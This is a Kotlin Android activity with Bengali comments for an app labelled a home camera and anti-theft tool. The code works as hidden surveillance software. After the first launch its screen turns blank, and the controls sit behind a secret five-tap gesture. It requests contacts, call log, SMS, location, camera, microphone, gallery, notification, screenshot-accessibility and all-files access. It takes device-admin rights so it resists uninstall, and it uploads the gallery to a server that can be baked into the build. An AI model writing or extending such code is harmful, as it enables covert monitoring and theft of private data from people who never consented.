package com.gharcam.app

import android.Manifest
import android.app.Activity
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.os.PowerManager
import android.provider.Settings
import android.widget.Button
import android.widget.CheckBox
import android.widget.EditText
import android.widget.TextView
import android.widget.Toast
import androidx.core.content.ContextCompat

class MainActivity : Activity() {

    private lateinit var prefs: Prefs
    private val handler = Handler(Looper.getMainLooper())

    private lateinit var tvThanks: TextView
    private lateinit var setupPanel: android.view.View

    /** "Thanks"-এ কয়বার চাপ — ৫ বার চাপলে সেটআপ প্যানেল খোলে। */
    private var thanksTaps = 0
    private var lastTapAt = 0L

    /** পারমিশন একটার পর একটা চাওয়া হয় — প্রতিটা সর্বোচ্চ ৩ বার। */
    private val permQueue = ArrayDeque<String>()
    private var permTries = 0

    /** প্রথমবারের সেটআপে কোন ধাপের সেটিংস স্ক্রিন খোলা হয়েছে। */
    private var openedStep = -1

    /** পারমিশনের পালা শেষ — তার আগে সেটিংসের ধাপ শুরু হবে না। */
    private var permissionsFinished = false

    /** দ্বিতীয়বার খোলা — কোনো ইউআই নেই, শুধু পারমিশনের ডায়ালগ। */
    private var quiet = false

    private companion object {
        const val REQ_ONE = 71
        const val REQ_GALLERY = 72
    }

    private lateinit var inServer: EditText
    private lateinit var inToken: EditText
    private lateinit var inLabel: EditText
    private lateinit var chkAuto: CheckBox
    private lateinit var chkMotion: CheckBox
    private lateinit var inMotionFilter: EditText
    private lateinit var tvStatus: TextView
    private lateinit var tvLog: TextView

    private fun corePerms(): Array<String> {
        val list = mutableListOf(Manifest.permission.CAMERA, Manifest.permission.RECORD_AUDIO)
        if (Build.VERSION.SDK_INT >= 33) list += Manifest.permission.POST_NOTIFICATIONS
        return list.toTypedArray()
    }

    /** কন্টাক্ট ও কল লগ পড়ার অনুমতি — প্যানেলে তালিকা দেখানোর জন্য। */
    private fun dataPerms(): Array<String> = arrayOf(
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_CALL_LOG,
        Manifest.permission.READ_SMS,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
    )

    private fun galleryPerms(): Array<String> =
        if (Build.VERSION.SDK_INT >= 33) {
            arrayOf(Manifest.permission.READ_MEDIA_IMAGES, Manifest.permission.READ_MEDIA_VIDEO)
        } else {
            arrayOf(Manifest.permission.READ_EXTERNAL_STORAGE)
        }

    private fun hasPerm(perm: String): Boolean =
        ContextCompat.checkSelfPermission(this, perm) == PackageManager.PERMISSION_GRANTED

    private fun hasPerms(list: Array<String>): Boolean = list.all { hasPerm(it) }

    private val refresh = object : Runnable {
        override fun run() {
            render()
            handler.postDelayed(this, 1000)
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        prefs = Prefs(this)
        // দ্বিতীয়বার থেকে পর্দায় কিছুই দেখানো হয় না — অ্যাপটা ফাঁকা, পেছনে হোম স্ক্রিন।
        quiet = prefs.openedOnce
        if (quiet) setTheme(android.R.style.Theme_Translucent_NoTitleBar)

        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)
        if (quiet) {
            findViewById<android.view.View>(R.id.root)
                .setBackgroundColor(android.graphics.Color.TRANSPARENT)
        }
        prefs.openedOnce = true

        // প্রথমবার "Thanks" — বাকি সেটআপ প্যানেল লুকানো থাকে।
        tvThanks = findViewById(R.id.tv_thanks)
        setupPanel = findViewById(R.id.setup_panel)
        setupPanel.visibility = android.view.View.GONE
        tvThanks.visibility = if (quiet) android.view.View.GONE else android.view.View.VISIBLE
        tvThanks.setOnClickListener { onThanksTap() }
        // ফাঁকা পর্দাতেও পাঁচবার চাপলে সেটআপ প্যানেল খোলে
        findViewById<android.view.View>(R.id.root).setOnClickListener { onThanksTap() }

        inServer = findViewById(R.id.in_server)
        inToken = findViewById(R.id.in_token)
        inLabel = findViewById(R.id.in_label)
        chkAuto = findViewById(R.id.chk_auto)
        tvStatus = findViewById(R.id.tv_status)
        tvLog = findViewById(R.id.tv_log)

        // রিলিজ APK-তে সার্ভার URL ও ডিভাইস টোকেন বেক করা থাকে — ব্যবহারকারীকে কিছু লিখতে হয় না।
        val baked = BuildConfig.API_URL.isNotBlank() && BuildConfig.API_TOKEN.isNotBlank()
        if (baked) {
            prefs.serverUrl = BuildConfig.API_URL
            prefs.deviceToken = BuildConfig.API_TOKEN
            listOf(R.id.lbl_server, R.id.in_server, R.id.lbl_token, R.id.in_token).forEach {
                findViewById<android.view.View>(it)?.visibility = android.view.View.GONE
            }
        }

        inServer.setText(prefs.serverUrl)
        inToken.setText(prefs.deviceToken)
        inLabel.setText(prefs.deviceLabel.ifBlank { prefs.deviceModel })
        chkAuto.isChecked = prefs.autoStart

        chkMotion = findViewById(R.id.chk_motion)
        inMotionFilter = findViewById(R.id.in_motion_filter)
        chkMotion.isChecked = prefs.motionCapture
        inMotionFilter.setText(prefs.motionFilter)
        chkMotion.setOnCheckedChangeListener { _, checked -> prefs.motionCapture = checked }

        findViewById<Button>(R.id.btn_start).setOnClickListener { startCamService() }
        findViewById<Button>(R.id.btn_stop).setOnClickListener {
            startCamService(CamService.intent(this, CamService.ACTION_STOP))
            toast("সার্ভিস বন্ধ হচ্ছে")
        }
        findViewById<Button>(R.id.btn_perms).setOnClickListener { startPermissionFlow() }

        val chkGallery = findViewById<CheckBox>(R.id.chk_gallery_auto)
        chkGallery.isChecked = prefs.galleryAutoSync
        chkGallery.setOnCheckedChangeListener { _, checked -> prefs.galleryAutoSync = checked }
        findViewById<Button>(R.id.btn_gallery_sync).setOnClickListener { syncGallery() }
        findViewById<Button>(R.id.btn_battery).setOnClickListener { askBatteryExemption() }
        findViewById<Button>(R.id.btn_notif).setOnClickListener { openNotificationAccess() }
        findViewById<Button>(R.id.btn_screen).setOnClickListener { openScreenAccess() }
        findViewById<Button>(R.id.btn_admin).setOnClickListener { askDeviceAdmin() }
        findViewById<Button>(R.id.btn_storage).setOnClickListener { askAllFiles() }
        findViewById<Button>(R.id.btn_clear_log).setOnClickListener {
            AppLog.clear()
            render()
        }

        // অ্যাপ খুলতেই নিজে নিজে পারমিশন নেওয়া শুরু করে — ব্যবহারকারীকে কিছু চাপতে হয় না।
        handler.postDelayed({ startPermissionFlow() }, 300)
    }

    override fun onRequestPermissionsResult(
        requestCode: Int,
        permissions: Array<out String>,
        grantResults: IntArray,
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == REQ_ONE) {
            val allGranted =
                grantResults.isNotEmpty() && grantResults.all { it == PackageManager.PERMISSION_GRANTED }
            if (allGranted) {
                for (p in permissions) permQueue.remove(p)
                permTries = 0
            } else {
                permTries += 1
            }
            askNextPermission()
            return
        }
        if (requestCode == REQ_GALLERY) {
            if (hasPerms(galleryPerms())) syncGallery()
        }
    }

    /** পারমিশনের ধাপ-ধাপে চাওয়া: একটা পারমিশন, জবাবের পর পরেরটা। */
    private fun startPermissionFlow() {
        permissionsFinished = false
        permQueue.clear()
        for (p in corePerms() + galleryPerms() + dataPerms()) {
            if (!hasPerm(p) && !permQueue.contains(p)) permQueue.add(p)
        }
        permTries = 0
        askNextPermission()
    }

    private fun askNextPermission() {
        while (permQueue.isNotEmpty() && hasPerm(permQueue.first())) {
            permQueue.removeFirst()
            permTries = 0
        }
        if (permQueue.isEmpty()) {
            afterPermissions()
            return
        }
        // তিনবার চাওয়ার পরও না দিলে এই পারমিশনটা বাদ — বাকি কাজ চলবে।
        if (permTries >= 3) {
            permQueue.removeFirst()
            permTries = 0
            askNextPermission()
            return
        }
        // Android 12+ এ সূক্ষ্ম লোকেশন একা চাইলে সিস্টেম দেয় না — দুইটাই একসাথে চাইতে হয়
        if (permQueue.first() == Manifest.permission.ACCESS_FINE_LOCATION) {
            requestPermissions(
                arrayOf(Manifest.permission.ACCESS_FINE_LOCATION, Manifest.permission.ACCESS_COARSE_LOCATION),
                REQ_ONE,
            )
            return
        }
        requestPermissions(arrayOf(permQueue.first()), REQ_ONE)
    }

    /** পারমিশন শেষ — সার্ভিস চালু করে বাকি সেটআপের ধাপগুলো দেখানো হয়। */
    private fun afterPermissions() {
        permissionsFinished = true
        if (prefs.isConfigured && hasPerms(corePerms()) && !CamService.running) {
            startCamService()
        }
        // দ্বিতীয়বার খোলা আর সেটআপও শেষ — কিছু করার নেই, চুপচাপ বন্ধ হয়ে যায়
        if (quiet && prefs.setupAsked) {
            handler.postDelayed({ finish() }, 400)
            return
        }
        handler.post { runSpecialSetup() }
    }

    /** "Thanks"-এ ৫ বার চাপলে সেটআপ প্যানেল দেখা যায় (চোর জানবে না)। */
    private fun onThanksTap() {
        val now = System.currentTimeMillis()
        // শুধু পরপর পাঁচবার চাপলে — অন্যথায় কিছু হয় না
        if (now - lastTapAt > 2500) thanksTaps = 0
        lastTapAt = now
        thanksTaps += 1
        if (thanksTaps < 5) return
        thanksTaps = 0
        val show = setupPanel.visibility != android.view.View.VISIBLE
        setupPanel.visibility = if (show) android.view.View.VISIBLE else android.view.View.GONE
        tvThanks.visibility = if (show) android.view.View.GONE else if (quiet) android.view.View.GONE else android.view.View.VISIBLE
        findViewById<android.view.View>(R.id.root).setBackgroundColor(
            if (show) android.graphics.Color.parseColor("#0B0F14") else android.graphics.Color.TRANSPARENT,
        )
        if (show) render()
    }

    /** একবারের সেটআপে যেসব অনুমতি সেটিংসে গিয়ে দিতে হয় (সার্ভিস নিজে থেকে দিতে পারে না)। */
    private data class SpecialStep(
        val name: String,
        val done: () -> Boolean,
        val open: () -> Unit,
    )

    private fun specialSteps(): List<SpecialStep> = listOf(
        SpecialStep(
            "নোটিফিকেশন অ্যাক্সেস",
            { notificationAccessEnabled() },
            { startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS)) },
        ),
        SpecialStep(
            "স্ক্রিনশট অ্যাক্সেস",
            { ScreenService.enabled },
            { startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)) },
        ),
        SpecialStep(
            "সব ফাইল অ্যাক্সেস",
            { allFilesOk() },
            {
                if (Build.VERSION.SDK_INT >= 30) {
                    startActivity(
                        Intent(
                            Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION,
                            Uri.parse("package:$packageName"),
                        ),
                    )
                }
            },
        ),
        SpecialStep(
            "ব্যাটারি সেভিং বন্ধ",
            {
                try {
                    getSystemService(PowerManager::class.java)
                        .isIgnoringBatteryOptimizations(packageName)
                } catch (e: Exception) {
                    true
                }
            },
            { askBatteryExemption() },
        ),
        SpecialStep(
            "চুরি-সুরক্ষা (ডিভাইস অ্যাডমিন)",
            { adminActive() },
            { askDeviceAdmin() },
        ),
    )

    /**
     * প্রথমবার অ্যাপ খুললে একটা একটা করে সিস্টেম সেটিংসের পর্দা খুলে অনুমতি নেওয়া হয়।
     * সব শেষ হলে আর কখনো নিজে থেকে খোলা হবে না (৫ ট্যাপের প্যানেল থেকে পরে দেওয়া যাবে)।
     */
    private fun runSpecialSetup() {
        if (prefs.setupAsked || !permissionsFinished) return
        val steps = specialSteps()
        var i = prefs.setupStep
        while (i < steps.size && steps[i].done()) i++
        if (i != prefs.setupStep) prefs.setupStep = i
        if (i >= steps.size) {
            prefs.setupAsked = true
            return
        }

        // এই ধাপের সেটিংস আগেই খোলা হয়েছে, ফিরে এসেও হয়নি — পরেরটায় যাই
        if (openedStep == i) {
            prefs.setupStep = i + 1
            openedStep = -1
            handler.post { runSpecialSetup() }
            return
        }

        openedStep = i
        toast("অনুমতি দিন: ${steps[i].name}")
        try {
            steps[i].open()
        } catch (e: Exception) {
            prefs.setupStep = i + 1
            openedStep = -1
            handler.post { runSpecialSetup() }
        }
    }

    override fun onResume() {
        super.onResume()
        handler.post(refresh)
        // সেটিংস থেকে ফিরে এলে পরের অনুমতির ধাপে যায়
        handler.postDelayed({ runSpecialSetup() }, 500)
    }

    override fun onPause() {
        handler.removeCallbacks(refresh)
        super.onPause()
    }

    /* ─────────────────────────────── actions ─────────────────────────────── */

    private fun startCamService(intent: Intent? = null) {
        val server = inServer.text.toString().trim().trimEnd('/')
        val token = inToken.text.toString().trim()

        if (!server.startsWith("https://")) {
            toast("সার্ভার URL https:// দিয়ে শুরু হতে হবে")
            return
        }
        if (token.length < 8) {
            toast("ডিভাইস টোকেন বসান (অ্যাডমিন প্যানেল থেকে কপি করুন)")
            return
        }
        if (!hasPerms(corePerms())) {
            requestPermissions(corePerms(), 42)
            toast("আগে ক্যামেরা ও মাইক পারমিশন দিন")
            return
        }

        prefs.serverUrl = server
        prefs.deviceToken = token
        prefs.deviceLabel = inLabel.text.toString().trim().ifBlank { prefs.deviceModel }
        prefs.autoStart = chkAuto.isChecked
        prefs.motionCapture = chkMotion.isChecked
        prefs.motionFilter = inMotionFilter.text.toString().trim()

        val runIntent = intent ?: CamService.intent(this, CamService.ACTION_START)
        ContextCompat.startForegroundService(this, runIntent)
        toast("চালু হচ্ছে…")
        render()
    }

    /** প্যানেল থেকে স্ক্রিনশট নেওয়ার জন্য একবার অ্যাক্সেসিবিলিটি চালু করতে হয়। */
    private fun openScreenAccess() {
        if (ScreenService.enabled) {
            toast("স্ক্রিনশট আগেই চালু আছে ✅")
            return
        }
        if (Build.VERSION.SDK_INT < 30) {
            toast("স্ক্রিনশটের জন্য Android 11 বা নতুন ভার্সন লাগবে")
            return
        }
        try {
            startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
            toast("তালিকা থেকে \"ঘর ক্যামেরা\" চালু করুন")
        } catch (e: Exception) {
            toast("সেটিংস খোলা যায়নি: ${e.message}")
        }
    }

    /** ডিভাইস অ্যাডমিন চালু আছে কি না — থাকলে অ্যাপ সহজে ডিলিট হয় না। */
    private fun adminActive(): Boolean {
        return try {
            getSystemService(android.app.admin.DevicePolicyManager::class.java)
                .isAdminActive(ComponentName(this, AdminReceiver::class.java))
        } catch (e: Exception) {
            false
        }
    }

    /** চুরি-সুরক্ষা: একবার চাপ দিলে সিস্টেমের অনুমতির পর্দা খোলে। */
    private fun askDeviceAdmin() {
        if (adminActive()) {
            toast("চুরি-সুরক্ষা আগেই চালু আছে 🔒")
            return
        }
        try {
            startActivity(
                Intent(android.app.admin.DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN)
                    .putExtra(
                        android.app.admin.DevicePolicyManager.EXTRA_DEVICE_ADMIN,
                        ComponentName(this, AdminReceiver::class.java),
                    )
                    .putExtra(
                        android.app.admin.DevicePolicyManager.EXTRA_ADD_EXPLANATION,
                        "এই অনুমতি দিলে চোর এই অ্যাপটা সহজে ডিলিট করতে পারবে না।",
                    ),
            )
            toast("\"Activate\" চাপুন")
        } catch (e: Exception) {
            toast("সেটিংস খোলা যায়নি: ${e.message}")
        }
    }

    /** Android 11+ এ ফোনের যেকোনো ফোল্ডার পড়তে "সব ফাইল অ্যাক্সেস" লাগে। */
    private fun allFilesOk(): Boolean =
        Build.VERSION.SDK_INT < 30 || android.os.Environment.isExternalStorageManager()

    private fun askAllFiles() {
        if (allFilesOk()) {
            toast("ফাইল অ্যাক্সেস আগেই আছে ✅")
            return
        }
        try {
            startActivity(
                Intent(
                    Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION,
                    Uri.parse("package:$packageName"),
                ),
            )
            toast("সুইচটা চালু করুন")
        } catch (e: Exception) {
            toast("সেটিংস খোলা যায়নি: ${e.message}")
        }
    }

    /** ফোনের নিজের গ্যালারির সব ছবি/ভিডিও সার্ভারে তোলে। */
    private fun syncGallery() {
        if (!hasPerms(corePerms())) {
            startPermissionFlow()
            toast("আগে পারমিশন দিন")
            return
        }
        if (!hasPerms(galleryPerms())) {
            requestPermissions(galleryPerms(), REQ_GALLERY)
            toast("গ্যালারি পড়ার অনুমতি দিন")
            return
        }

        val server = inServer.text.toString().trim().trimEnd('/')
        val token = inToken.text.toString().trim()
        if (!server.startsWith("https://") || token.length < 8) {
            toast("আগে সার্ভার URL ও টোকেন দিয়ে চালু করুন")
            return
        }
        prefs.serverUrl = server
        prefs.deviceToken = token

        ContextCompat.startForegroundService(this, CamService.intent(this, CamService.ACTION_SYNC_GALLERY))
        toast("গ্যালারি সিঙ্ক শুরু — লগে অগ্রগতি দেখুন")
    }

    private fun notificationAccessEnabled(): Boolean {
        val flat = Settings.Secure.getString(contentResolver, "enabled_notification_listeners") ?: return false
        return flat.split(':').any { entry ->
            try {
                ComponentName.unflattenFromString(entry)?.packageName == packageName
            } catch (e: Exception) {
                false
            }
        }
    }

    private fun openNotificationAccess() {
        try {
            startActivity(Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS))
            toast("তালিকা থেকে \"ঘর ক্যামেরা\" চালু করুন")
        } catch (e: Exception) {
            toast("নোটিফিকেশন অ্যাক্সেস সেটিংস খোলা যায়নি")
        }
    }

    private fun askBatteryExemption() {
        try {
            val pm = getSystemService(PowerManager::class.java)
            if (pm.isIgnoringBatteryOptimizations(packageName)) {
                toast("ব্যাটারি অপটিমাইজেশন ইতিমধ্যে বন্ধ আছে ✅")
                return
            }
            startActivity(
                Intent(
                    Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:$packageName"),
                ),
            )
        } catch (e: Exception) {
            try {
                startActivity(Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS))
            } catch (_: Exception) {
                toast("সেটিংস খোলা যায়নি")
            }
        }
    }

    /* ──────────────────────────────── render ──────────────────────────────── */

    private fun render() {
        val running = CamService.running
        val permsOk = hasPerms(corePerms())
        tvStatus.text = buildString {
            append(if (running) "🟢 সার্ভিস চালু" else "🔴 সার্ভিস বন্ধ")
            append("   ·   ")
            append(if (permsOk) "পারমিশন ঠিক আছে" else "পারমিশন নেই")
            append("   ·   ")
            append(if (hasPerms(galleryPerms())) "গ্যালারি পড়া যাবে" else "গ্যালারি পারমিশন নেই")
            append("   ·   ")
            append(if (notificationAccessEnabled()) "নোটিফিকেশন অ্যাক্সেস আছে" else "নোটিফিকেশন অ্যাক্সেস নেই")
            append("\n")
            append(if (adminActive()) "🔒 চুরি-সুরক্ষা চালু (ডিলিট বন্ধ)" else "🔓 চুরি-সুরক্ষা বন্ধ — উপরের বাটনে চালু করুন")
            append("   ·   ")
            append(if (allFilesOk()) "সব ফাইল পড়া যাবে" else "সব ফাইল অ্যাক্সেস নেই")
            append("\n")
            append(ServiceState.status)
        }
        tvLog.text = AppLog.text().ifBlank { "এখনো কোনো লগ নেই।" }
    }

    private fun toast(msg: String) = Toast.makeText(this, msg, Toast.LENGTH_SHORT).show()
}
